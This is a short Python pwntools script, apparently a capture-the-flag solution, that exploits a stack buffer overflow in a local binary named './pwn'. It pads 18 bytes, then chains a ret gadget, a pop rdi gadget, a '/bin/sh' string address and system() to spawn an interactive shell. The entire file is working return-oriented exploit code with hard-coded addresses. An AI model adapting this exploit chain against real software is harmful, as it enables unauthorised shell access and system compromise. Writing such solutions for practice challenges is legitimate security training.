from pwn import*
p = process('./pwn')
offset = 18
ret = 0x00000000004004fe
binsh = 0x0400808
system = 0x0400520
pop_rdi = 0x00000000004007e3
payload = b'a' * 18 + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)
p.sendline(payload)
p.interactive()
